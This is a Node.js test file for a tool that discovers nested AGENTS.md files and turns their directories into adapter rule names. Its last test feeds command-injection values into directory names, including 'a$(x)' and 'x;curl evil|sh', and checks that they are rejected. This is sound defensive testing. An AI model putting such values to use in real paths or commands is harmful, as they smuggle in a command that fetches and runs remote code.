import { test } from 'node:test';
import assert from 'node:assert/strict';
import { isVendored, directoryRules, adapterName, adapterCollisions } from '../../../skills/agent-docs/kit/lib/discover.mjs';
import { DEFAULT_CONFIG } from '../../../skills/agent-docs/kit/lib/config.mjs';
import { SyncError } from '../../../skills/agent-docs/kit/lib/errors.mjs';

test('isVendored matches by path segment prefix', () => {
  assert.equal(isVendored('node_modules/x', DEFAULT_CONFIG), true);
  assert.equal(isVendored('node_modules', DEFAULT_CONFIG), true);
  assert.equal(isVendored('node_modules_extra/x', DEFAULT_CONFIG), false);
  assert.equal(isVendored('src/node_modules/x', DEFAULT_CONFIG), false);
  assert.equal(isVendored('src/x', { ...DEFAULT_CONFIG, vendored: ['**/gen/'] }), false);
  assert.equal(isVendored('src/gen/x', { ...DEFAULT_CONFIG, vendored: ['**/gen/'] }), true);
});

test('directoryRules lists dirs of nested AGENTS.md, sorted, skipping root and vendored', () => {
  const tracked = [
    'AGENTS.md', 'node_modules/x/AGENTS.md', 'supabase/functions/AGENTS.md',
    'supabase/AGENTS.md', 'supabase/README.md', 'docs/AGENTS.mdx',
  ];
  assert.deepEqual(directoryRules(tracked, DEFAULT_CONFIG), ['supabase', 'supabase/functions']);
});

test('directoryRules rejects a directory name the adapters cannot carry', () => {
  assert.throws(() => directoryRules(['docs/Análisis de datos/AGENTS.md'], DEFAULT_CONFIG),
    (e) => e instanceof SyncError && /rename docs\/Análisis de datos/.test(e.message));
  assert.throws(() => directoryRules(["a'b/AGENTS.md"], DEFAULT_CONFIG), /rename/);
  assert.throws(() => directoryRules(['a`b/AGENTS.md'], DEFAULT_CONFIG), /rename/);
  assert.deepEqual(directoryRules(['vendor/my lib/AGENTS.md'], DEFAULT_CONFIG), []);
});

test('adapterName flattens slashes and reserves claude', () => {
  assert.equal(adapterName('supabase/functions'), 'supabase-functions');
  assert.equal(adapterName('claude'), 'dir-claude');
  assert.equal(adapterName('src'), 'src');
});

test('adapterCollisions names both directories', () => {
  assert.deepEqual(adapterCollisions(['a-b', 'a/b']), [['a-b', 'a/b']]);
  assert.deepEqual(adapterCollisions(['claude', 'dir-claude']), [['claude', 'dir-claude']]);
  assert.deepEqual(adapterCollisions(['a', 'b/c']), []);
});

test('directoryRules rejects shell metacharacters in a directory name; letters, digits and . _ - pass', () => {
  for (const d of ['a;b', 'a$(x)', 'a`x`', 'a|b', 'x;curl evil|sh', 'a&b', 'a>b']) {
    assert.throws(() => directoryRules([`${d}/AGENTS.md`], DEFAULT_CONFIG), /rename/, d);
  }
  assert.deepEqual(directoryRules(['docs-v2/AGENTS.md', 'módulo/AGENTS.md', 'a_b.c/d/AGENTS.md'], DEFAULT_CONFIG),
    ['a_b.c/d', 'docs-v2', 'módulo']);
  assert.deepEqual(directoryRules(['node_modules/a;b/AGENTS.md'], DEFAULT_CONFIG), []);
});
